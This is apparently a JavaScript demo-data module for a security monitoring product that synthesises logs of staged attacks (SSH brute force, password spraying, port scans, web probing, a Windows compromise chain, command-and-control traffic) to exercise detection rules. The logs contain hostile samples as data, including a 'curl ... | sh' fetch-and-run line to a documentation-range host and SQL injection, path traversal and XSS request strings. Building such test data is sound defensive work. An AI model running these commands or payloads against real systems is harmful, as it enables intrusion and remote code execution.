'use strict';

const db = require('../db');
const { ingest } = require('./pipeline');
const intel = require('./intel');
const { fail } = require('../utils/validate');

/*
 * Demonstration data. Lines are written in the real vendor formats and pass through the same parsers, rules and playbooks as collected logs.
 * Every record is stored with data_origin='simulated'. Addresses are RFC 5737 documentation ranges, so none belongs to a real party.
 */
const pad = (n) => String(n).padStart(2, '0');
const MONTH = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const iso = (t) => new Date(t).toISOString();
const sys = (t) => `${iso(t).slice(0, 19)}Z`;
const clf = (t) => { const d = new Date(t); return `${pad(d.getUTCDate())}/${MONTH[d.getUTCMonth()]}/${d.getUTCFullYear()}:${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())} +0000`; };
const winEvent = (t, id, host, data) => `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>${id}</EventID><TimeCreated SystemTime='${iso(t)}'/><Computer>${host}</Computer></System><EventData>${Object.entries(data).map(([k, v]) => `<Data Name='${k}'>${String(v).replace(/&/g, '&amp;').replace(/</g, '&lt;')}</Data>`).join('')}</EventData></Event>`;
const EICAR_SHA256 = '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f';

/** Deterministic pseudo-random numbers, so the same base time always produces the same dataset. */
function random(seed) { let s = seed >>> 0; return () => { s = (s * 1664525 + 1013904223) >>> 0; return s / 4294967296; }; }

function build(now = Date.now()) {
  const M = 60000, H = 60 * M, rnd = random(20261), int = (n) => Math.floor(rnd() * n), pick = (l) => l[int(l.length)];
  const linux = [], win = [], web = [], fw = [], net = [], auth = [], app = [];
  const staff = [['asha.rao', '203.0.113.20'], ['ben.cole', '203.0.113.24'], ['carla.diaz', '203.0.113.31'], ['deepa.nair', '203.0.113.36']];
  // Background activity across a week.
  for (let i = 0; i < 420; i += 1) {
    const t = now - int(7 * 24 * 60) * M - int(60) * 1000;
    const [user, ip] = pick(staff);
    const kind = int(6);
    if (kind === 0) linux.push([t, `${sys(t)} app-linux-01 sshd[${1000 + int(9000)}]: Accepted publickey for ${user} from ${ip} port ${40000 + int(9999)} ssh2`]);
    else if (kind === 1) win.push([t, winEvent(t, 4624, 'WKS-FIN-07', { TargetUserName: user, IpAddress: ip, LogonType: 10 })]);
    else if (kind === 2) web.push([t, `${ip} - - [${clf(t)}] "GET ${pick(['/', '/products', '/api/orders?id=' + int(900), '/assets/app.css'])} HTTP/1.1" ${pick([200, 200, 200, 304, 404])} ${500 + int(9000)} "-" "Mozilla/5.0"`]);
    else if (kind === 3) fw.push([t, `${sys(t)} fw-edge-01 kernel: [UFW ALLOW] IN=eth0 OUT= SRC=${ip} DST=10.20.0.10 LEN=60 PROTO=TCP SPT=${40000 + int(9999)} DPT=443`]);
    else if (kind === 4) net.push([t, JSON.stringify({ ts: t / 1000, 'id.orig_h': `10.20.0.${20 + int(20)}`, 'id.orig_p': 40000 + int(9999), 'id.resp_h': '198.51.100.140', 'id.resp_p': 443, proto: 'tcp', service: 'ssl', orig_bytes: 2000 + int(400000), conn_state: 'SF', host: 'sensor-01' })]);
    else app.push([t, JSON.stringify({ timestamp: iso(t), level: pick(['info', 'info', 'warn']), component: 'orders', host: 'app-linux-01', message: pick(['Order synchronized', 'Cache refreshed', 'Slow query: 1.2 s']) })]);
  }
  const at = (hours, minutes = 0, seconds = 0) => now - hours * H + minutes * M + seconds * 1000;
  // 1. SSH brute force that ends in a successful sign-in, then persistence.
  for (let i = 0; i < 18; i += 1) linux.push([at(5, 0, i * 20), `${sys(at(5, 0, i * 20))} app-linux-01 sshd[7001]: Failed password for deploy from 198.51.100.23 port ${50000 + i} ssh2`]);
  linux.push([at(5, 7), `${sys(at(5, 7))} app-linux-01 sshd[7001]: Accepted password for deploy from 198.51.100.23 port 50100 ssh2`]);
  linux.push([at(5, 11), `${sys(at(5, 11))} app-linux-01 sudo:   deploy : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash`]);
  linux.push([at(5, 14), `${sys(at(5, 14))} app-linux-01 audit: path="/home/deploy/.ssh/authorized_keys" user="deploy" exe="/usr/bin/tee"`]);
  linux.push([at(5, 16), `${sys(at(5, 16))} app-linux-01 audit: cmd="curl http://203.0.113.200/i.sh | sh" user="deploy" exe="/usr/bin/bash"`]);
  // 2. Password spraying against the VPN.
  ['asha.rao', 'ben.cole', 'carla.diaz', 'deepa.nair', 'finance', 'helpdesk', 'backup'].forEach((u, i) => auth.push([at(9, i), JSON.stringify({ timestamp: iso(at(9, i)), username: u, src_ip: '192.0.2.66', outcome: 'failure', hostname: 'vpn-gw-01', message: 'VPN sign-in rejected' })]));
  // 3. A sign-in from an unusual country shortly after a normal one.
  auth.push([at(3), JSON.stringify({ timestamp: iso(at(3)), username: 'carla.diaz', src_ip: '203.0.113.31', outcome: 'success', hostname: 'vpn-gw-01' })]);
  auth.push([at(2), JSON.stringify({ timestamp: iso(at(2)), username: 'carla.diaz', src_ip: '198.51.100.70', outcome: 'success', hostname: 'vpn-gw-01' })]);
  // 4. Port scan at the edge.
  [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 27017].forEach((port, i) => fw.push([at(11, 0, i * 3), `${sys(at(11, 0, i * 3))} fw-edge-01 kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.0.2.140 DST=10.20.0.10 LEN=44 PROTO=TCP SPT=41000 DPT=${port}`]));
  // 5. Web probing.
  ["/products?id=1'%20OR%20'1'='1", '/products?id=1+UNION+SELECT+username,password+FROM+users', '/download?file=../../../../etc/passwd', '/search?q=%3Cscript%3Ealert(1)%3C/script%3E', '/.env'].forEach((p, i) => web.push([at(7, 0, i * 9), `192.0.2.201 - - [${clf(at(7, 0, i * 9))}] "GET ${p} HTTP/1.1" ${i === 4 ? 404 : 403} 312 "-" "sqlmap/1.8"`]));
  for (let i = 0; i < 14; i += 1) web.push([at(6, 0, i * 12), `203.0.113.150 - - [${clf(at(6, 0, i * 12))}] "GET /admin/${pick(['users', 'config', 'backup', 'logs'])}/${i} HTTP/1.1" 403 180 "-" "python-requests/2.32"`]);
  // 6. Workstation compromise chain on Windows.
  const wks = 'WKS-FIN-07';
  win.push([at(4), winEvent(at(4), 4688, wks, { SubjectUserName: 'ben.cole', NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe -NoP -W Hidden -enc RABlAG0AbwAgAG8AbgBsAHkAIAAtACAAbgBvAHQAIAByAGUAYQBsAA==', ParentProcessName: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE' })]);
  win.push([at(4, 3), winEvent(at(4, 3), 1116, wks, { 'Threat Name': 'EICAR-Test-File (test signature)', Path: 'C:\\Users\\ben.cole\\Downloads\\invoice.zip', SHA256: EICAR_SHA256 })]);
  win.push([at(4, 6), winEvent(at(4, 6), 4732, wks, { SubjectUserName: 'ben.cole', MemberName: 'svc-update', TargetUserName: 'Administrators' })]);
  win.push([at(4, 8), winEvent(at(4, 8), 4698, wks, { SubjectUserName: 'ben.cole', TaskName: '\\Updater' })]);
  win.push([at(4, 20), winEvent(at(4, 20), 1102, wks, { SubjectUserName: 'ben.cole' })]);
  // 7. Command-and-control style connection and a large upload.
  for (let i = 0; i < 6; i += 1) net.push([at(4, 10 + i * 5), JSON.stringify({ ts: at(4, 10 + i * 5) / 1000, 'id.orig_h': '10.20.0.27', 'id.orig_p': 49000 + i, 'id.resp_h': '203.0.113.200', 'id.resp_p': 4444, proto: 'tcp', orig_bytes: 900, conn_state: 'SF', host: 'sensor-01' })]);
  for (let i = 0; i < 4; i += 1) net.push([at(3, 20 + i * 5), JSON.stringify({ ts: at(3, 20 + i * 5) / 1000, 'id.orig_h': '10.20.0.27', 'id.orig_p': 49100 + i, 'id.resp_h': '198.51.100.210', 'id.resp_p': 443, proto: 'tcp', service: 'ssl', orig_bytes: 210 * 1048576, conn_state: 'SF', host: 'sensor-01' })]);
  net.push([at(4, 12), JSON.stringify({ timestamp: iso(at(4, 12)), event_type: 'alert', src_ip: '10.20.0.27', src_port: 49001, dest_ip: '203.0.113.200', dest_port: 4444, proto: 'TCP', host: 'sensor-01', alert: { signature: 'DEMO outbound connection to listed host', signature_id: 9000001, severity: 1, action: 'allowed' } })]);
  const lines = (list) => list.filter(([t]) => t <= now).sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n');
  return { linux_auth: lines(linux), windows_security: lines(win), web_access: lines(web), firewall: lines(fw), network: lines(net), authentication: lines(auth), application: lines(app) };
}
const DEMO_IOCS = [
  { type: 'ip', value: '203.0.113.200', threat_type: 'c2_demo', severity: 'critical', confidence: 90, description: 'Fictional command-and-control address for the demonstration.' },
  { type: 'hash', value: EICAR_SHA256, threat_type: 'test_file', severity: 'high', confidence: 100, description: 'EICAR antivirus test file. Harmless by design.' }
];
const loaded = () => Boolean(db.prepare("SELECT 1 FROM ingest_batches WHERE label='Demo dataset' LIMIT 1").get());
function load(adminId = null) {
  if (loaded()) fail('The demo dataset is already loaded. Clear it first to load a fresh copy.', 409);
  intel.addIocs(DEMO_IOCS, { source: 'Demo dataset', data_origin: 'simulated', created_by: adminId });
  const totals = { received: 0, accepted: 0, alerts_created: 0 };
  for (const [sourceType, payload] of Object.entries(build())) {
    const r = ingest({ sourceType, payload, origin: 'simulated', label: 'Demo dataset', adminId, hostname: sourceType === 'web_access' ? 'web-01' : null });
    for (const k of Object.keys(totals)) totals[k] += r[k];
  }
  return totals;
}
/** Removes demonstration records only. Collected data and the original v2 login events stay. */
function clear() {
  stopStream();
  return db.transaction(() => {
    const incidents = db.prepare("DELETE FROM incidents WHERE data_origin='simulated'").run().changes;
    const alerts = db.prepare("DELETE FROM detection_alerts WHERE data_origin='simulated' AND legacy_alert_id IS NULL").run().changes;
    const events = db.prepare("DELETE FROM security_events WHERE data_origin='simulated' AND legacy_event_id IS NULL").run().changes;
    db.prepare("DELETE FROM iocs WHERE data_origin='simulated'").run();
    db.prepare("DELETE FROM endpoints WHERE data_origin='simulated'").run();
    db.prepare("DELETE FROM ingest_batches WHERE data_origin='simulated'").run();
    return { incidents, alerts, events };
  })();
}

/* ---------- Live stream: a few simulated lines every couple of seconds, stopped automatically ---------- */
let timer = null, stopAt = 0;
function startStream(minutes = 10) {
  stopStream();
  stopAt = Date.now() + minutes * 60000;
  const rnd = random(Date.now()), int = (n) => Math.floor(rnd() * n);
  let attack = null;
  timer = setInterval(() => {
    if (Date.now() > stopAt) return stopStream();
    const t = Date.now(), send = (sourceType, payload, hostname) => ingest({ sourceType, payload, origin: 'simulated', label: 'Live simulation', hostname });
    try {
      if (attack) { send('linux_auth', `${sys(t)} app-linux-01 sshd[${t % 9999}]: Failed password for ${attack.user} from ${attack.ip} port ${40000 + int(9999)} ssh2`); if ((attack.left -= 1) <= 0) attack = null; return; }
      const r = int(12);
      if (r === 0) attack = { ip: `192.0.2.${1 + int(254)}`, user: ['root', 'admin', 'deploy', 'oracle'][int(4)], left: 6 + int(6) };
      else if (r < 5) send('web_access', `203.0.113.${20 + int(20)} - - [${clf(t)}] "GET /api/orders?id=${int(900)} HTTP/1.1" 200 ${500 + int(5000)} "-" "Mozilla/5.0"`, 'web-01');
      else if (r < 8) send('firewall', `${sys(t)} fw-edge-01 kernel: [UFW ${int(3) ? 'ALLOW' : 'BLOCK'}] IN=eth0 OUT= SRC=203.0.113.${20 + int(20)} DST=10.20.0.10 LEN=60 PROTO=TCP SPT=${40000 + int(9999)} DPT=443`);
      else send('linux_auth', `${sys(t)} app-linux-01 sshd[${t % 9999}]: Accepted publickey for asha.rao from 203.0.113.20 port ${40000 + int(9999)} ssh2`);
    } catch (error) { console.error('[BlueWatch] demo stream stopped:', error.message); stopStream(); }
  }, 2000);
  timer.unref();
  return streamStatus();
}
function stopStream() { clearInterval(timer); timer = null; }
const streamStatus = () => ({ running: Boolean(timer), stops_at: timer ? new Date(stopAt).toISOString() : null });

module.exports = { build, load, loaded, clear, startStream, stopStream, streamStatus };

if (require.main === module) {
  const playbooks = require('./playbooks');
  if (process.argv[2] === 'clear') console.log('Removed demonstration records:', clear());
  else { console.log('Loaded demonstration dataset:', load()); }
  playbooks.idle().then(() => db.close());
}
